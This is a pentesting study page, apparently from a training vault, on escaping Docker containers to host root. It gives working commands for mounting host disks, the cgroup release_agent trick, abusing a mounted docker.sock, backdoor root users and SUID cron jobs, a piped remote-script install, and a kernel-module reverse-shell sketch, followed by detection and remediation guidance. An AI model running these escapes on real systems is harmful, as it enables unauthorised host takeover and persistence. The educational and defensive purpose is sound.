# Container and Docker Escape

**Container escape is the act of breaking out of a Docker/OCI container and gaining code execution on the underlying host — usually as host `root`.** Containers are *not* a strong security boundary: they are just Linux processes isolated with namespaces, cgroups, capabilities, and (optionally) seccomp/AppArmor. When any of those controls is loosened — a `--privileged` flag, a mounted Docker socket, an over-granted capability, or a host path bind-mounted inside — a foothold in the container becomes full control of the host. This is a bread-and-butter escalation in **OSCP**/**PNPT** boxes (you pop a web app, land in a container, then pivot to the host), a common **CRTP**/red-team pivot, and a core skill for **cloud / Kubernetes** pentests where the "host" may be a node holding kubelet credentials or a cloud metadata identity.

> [!warning] Lab-only. Several PoCs below are **untested in this vault** and are marked as such. Only run these against systems you are authorized to test — a successful escape is host-level compromise.

## Concept — why escape is possible

A container shares the host **kernel**. Isolation is provided by:

- **Namespaces** (`pid`, `mnt`, `net`, `ipc`, `uts`, `user`) — separate the container's view of processes, mounts, network, etc.
- **cgroups** — resource limits (and, historically, a `release_agent` escape primitive).
- **Capabilities** — the container drops most root capabilities by default; over-granting them re-enables kernel operations.
- **seccomp / AppArmor / SELinux** — syscall + MAC filtering (disabled by `--privileged`).

Break any one of these and you can typically read/write the host filesystem or load kernel code. The escape almost always ends the same way: **write a host-root file** (SSH key, cron job, SUID binary) or **spawn a process in the host namespaces**.

## Enumeration — "am I in a container, and how weak is it?"

```bash
# 1) Are we containerized?
ls -la /.dockerenv                 # Docker drops this marker file at /
cat /proc/1/cgroup                 # lines mention 'docker', 'kubepods', 'containerd', 'lxc'
cat /proc/self/mountinfo | grep -i 'docker\|overlay'
systemd-detect-virt -c            # prints 'docker' / 'lxc' / 'none'
hostname                           # often a 12-char container ID

# 2) What am I? user + capabilities
id
capsh --print                      # bounding/effective caps — look for dangerous ones (below)
grep Cap /proc/self/status         # CapEff hex; decode with: capsh --decode=0x<hex>

# 3) Secrets & mounts that lead out of the box
env                                # baked-in creds, DB passwords, cloud/API tokens, K8s vars
mount ; cat /proc/mounts           # host paths bind-mounted in? (/ , /root , /etc , /var/run)
ls -la /var/run/docker.sock        # mounted Docker socket == game over (see below)
findmnt                            # tree view of mounts

# 4) Privileged? cheap tells
cat /proc/self/status | grep -i seccomp   # Seccomp: 0 => no seccomp (often --privileged)
ls /dev                            # a --privileged container sees host block devices (sda, dm-*, nvme*)
fdisk -l 2>/dev/null               # can we see host disks?
```

Fast triage with tooling (drop a static binary in):

```bash
# deepce — dedicated container-escape enumerator/exploiter
curl -sL https://github.com/stealthcopter/deepce/raw/main/deepce.sh | sh
./deepce.sh --no-enumeration --exploit PRIVILEGED   # targeted exploit mode

# linpeas also has a solid container section
./linpeas.sh -o container
# amicontained (Jessie Frazelle) — prints namespaces, caps, seccomp mode
amicontained
```

**Decision tree:** docker.sock mounted → use the socket. `--privileged` / host disk visible → mount it. Dangerous capability (`SYS_ADMIN`, `DAC_READ_SEARCH`, `SYS_PTRACE`, `SYS_MODULE`) → cap-specific vector. Host path bind-mounted → write into it directly.

## Escape vector 1 — Privileged container (`--privileged`)

`--privileged` disables seccomp/AppArmor, grants **all** capabilities, and exposes host devices under `/dev`. Two reliable escapes:

### 1a. Mount the host disk

```bash
# Identify the host root disk (visible only because we're privileged)
fdisk -l                       # e.g. /dev/sda1  or  /dev/vda1  or  /dev/mapper/... 
mkdir -p /mnt/host
mount /dev/sda1 /mnt/host      # mount host root FS read-write inside the container

# Now you ARE on the host filesystem as root:
cat /mnt/host/etc/shadow                       # proof
mkdir -p /mnt/host/root/.ssh
echo 'ssh-ed25519 AAAA...attacker' >> /mnt/host/root/.ssh/authorized_keys  # persist
# or drop a host cron / a SUID bash copy:
cp /bin/bash /mnt/host/tmp/rootbash && chmod 4755 /mnt/host/tmp/rootbash
```

### 1b. cgroup v1 `release_agent` (no host disk needed)

Classic PoC — abuses the cgroup `release_agent`, which the **host** kernel executes as root when the last task in a cgroup exits. *Untested in this vault; works only on cgroup **v1** and requires `CAP_SYS_ADMIN` (present with `--privileged`).*

```bash
# text — release_agent escape (cgroup v1)
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp && mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab | head -1)
echo "$host_path/cmd" > /tmp/cgrp/release_agent
cat > /cmd <<'EOF'
#!/bin/sh
cat /etc/shadow > /output          # runs on the HOST as root
EOF
chmod +x /cmd
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"   # triggers release_agent -> /cmd on host
cat /output
```

## Escape vector 2 — Mounted Docker socket (`/var/run/docker.sock`)

If `docker.sock` is bind-mounted into the container, you can talk to the **host's** Docker daemon (runs as root) and launch a *new* privileged container that mounts the host FS. This is one of the most common real-world escapes (CI runners, monitoring agents, "docker-in-docker" setups).

```bash
# If the docker CLI is present in the container:
docker -H unix:///var/run/docker.sock ps
docker -H unix:///var/run/docker.sock run -it --rm --privileged \
       -v /:/host alpine chroot /host sh        # you are now host root

# No docker CLI? Drive the API with curl over the socket:
curl -s --unix-socket /var/run/docker.sock http://localhost/images/json | head
# (create + start a container with / bind-mounted, then exec into it — same effect)
```

Even without `--privileged`, `-v /:/host` alone gives full host filesystem read/write via the new container, which is sufficient to plant an SSH key or cron.

## Escape vector 3 — Dangerous capabilities

Check `capsh --print`. Notable escape-enabling caps:

- **`CAP_SYS_ADMIN`** — the "new root": enables `mount`, cgroup tricks (release_agent above), and more. Present with `--privileged`.
- **`CAP_SYS_PTRACE`** (+ shared PID ns / `--pid=host`) — `ptrace` into a host process and inject shellcode to run code in the host context.
- **`CAP_SYS_MODULE`** — load a malicious kernel module (`insmod evil.ko`) → arbitrary kernel-level code = full host compromise.
- **`CAP_DAC_READ_SEARCH`** — bypasses file *read* permission checks. Enables the **"shocker"** attack: use `open_by_handle_at()` to brute-force host inode handles and read arbitrary host files (e.g. `/etc/shadow`) even without a mount. *Concept/untested here — PoC: gabrtv/shocker / the CAP_DAC_READ_SEARCH exploit in deepce.*

```bash
# CAP_SYS_MODULE PoC sketch (untested) — malicious kernel module runs a reverse shell as root
# reverse-shell.c compiled to reverse-shell.ko, then:
insmod reverse-shell.ko        # host kernel executes our module init -> root on host
```

## Escape vector 4 — Host paths bind-mounted in

Sensitive host directories mounted into the container are a direct write-primitive to the host — no capability needed:

- **`/`** or **`/host`** → chroot / write anything.
- **`/root`** → drop `~/.ssh/authorized_keys`.
- **`/etc`** → add a root user to `/etc/passwd`, edit `/etc/crontab`, or add a sudoers rule.
- **`/var/run/docker.sock`** → vector 2.
- **`/var/spool/cron` or `/etc/cron.d`** → schedule a root job on the host.

```bash
mount | grep -E ' /(host|root|etc|mnt) '     # spot the mounted host path
# e.g. host /etc mounted at /host-etc:
echo 'root2:$1$xyz$HASH:0:0:root:/root:/bin/bash' >> /host-etc/passwd   # openssl passwd -1
echo '* * * * * root cp /bin/bash /tmp/rb && chmod 4755 /tmp/rb' >> /host-etc/crontab
```

## Escape vector 5 — runc overwrite (CVE-2019-5736) *(concept)*

`runc` is the runtime that actually spawns containers. **CVE-2019-5736** lets a malicious image/container **overwrite the host `runc` binary** by abusing a `/proc/self/exe` file descriptor during `docker exec`. The next time an admin runs `docker exec`/`docker run`, the trojaned `runc` executes attacker code **as root on the host**. Requires either a malicious image the victim runs, or the ability to `exec` into an attacker-controlled container. Patched in runc ≥ 1.0-rc7 / Docker 18.09.2. *Listed as a concept — no PoC run in this vault; reference: Dragon Sector / Aleksa Sarai advisory.*

## Evidence to capture

- `id` / `hostname` **inside** the container (foothold), then the **host's** `/etc/shadow`, `/etc/hostname`, or `hostname -f` **after** escape — showing you crossed the boundary.
- The mount command output proving a host block device or host path is mounted (`mount /dev/sda1 /mnt/host`).
- A planted artefact you control: host `~/.ssh/authorized_keys`, a `/tmp/rootbash` SUID copy (`ls -la` showing `-rwsr-xr-x root`), or `chroot /host id` returning `uid=0` on the host namespace.

## Detection / Blue-team

- **Falco** (CNCF runtime security) ships default rules that fire on classic escape behaviour: `Launch Privileged Container`, `Change thread namespace`, `Write below root`, `Redirect STDOUT/STDIN to Container Shell`, `Modify binary dirs`, and mounts of `docker.sock`. This is the highest-signal detection.
- **auditd / eBPF**: alert on `mount` syscalls from within a container, `insmod`/`finit_module`, `ptrace` across the PID namespace, and writes to host paths like `/etc/crontab`, `/root/.ssh`, or the `runc` binary.
- **Audit for privileged posture**: inventory running containers for `--privileged`, added capabilities, `docker.sock` mounts, and host bind-mounts (`docker inspect`, or admission-controller policies in Kubernetes). Kubernetes: **Pod Security Admission** (`restricted` profile), OPA/Gatekeeper, or Kyverno to deny privileged/hostPath pods.
- Unexpected new containers spawned via the Docker API, or `docker run --privileged -v /:/host` in daemon logs, are strong IOCs.

## Remediation

- **Never run `--privileged`** in production; if you need one capability, add just that one (`--cap-add`) and **`--cap-drop=ALL`** the rest.
- **Do not mount `docker.sock`** into containers. If a container must orchestrate Docker, use a brokered/rootless approach or a socket proxy with a restricted API allow-list (e.g. Tecnativa docker-socket-proxy).
- **Avoid host bind-mounts** of `/`, `/root`, `/etc`, `/var/run`; mount only the minimum, **read-only** (`:ro`) where possible.
- **Enable user namespaces** (`userns-remap`) so container root maps to an unprivileged host UID.
- **Keep seccomp + AppArmor/SELinux on** (the defaults block many escape syscalls) and run **read-only rootfs** (`--read-only`) with `--security-opt=no-new-privileges`.
- **Patch** Docker/runc/containerd (CVE-2019-5736 and successors) and the host kernel.
- For hostile/multi-tenant workloads use a **sandboxed runtime**: **gVisor** (runsc) or **Kata Containers** (micro-VM) to remove the shared-kernel weakness entirely.

## Related

- [Linux Privilege Escalation](README.md) — parent Linux privesc index; container escape is the "you're on the host now" pivot.
- Docker — Docker fundamentals, images, and administration.
- [Linux Capabilities](Linux-Capabilities.md) — capability model behind vectors like `CAP_SYS_ADMIN` / `CAP_DAC_READ_SEARCH`.
- Kubernetes and Container Attacks — the same escapes applied to K8s nodes, plus kubelet/metadata pivots.

## References

- HackTricks — Docker Breakout / Privilege Escalation: https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/docker-security/index.html
- Trail of Bits — "Understanding Docker container escapes": https://blog.trailofbits.com/2019/07/19/understanding-docker-container-escapes/
- deepce (container enumeration/escape): https://github.com/stealthcopter/deepce
- CVE-2019-5736 (runc) advisory: https://nvd.nist.gov/vuln/detail/CVE-2019-5736
- Falco default rules: https://github.com/falcosecurity/rules
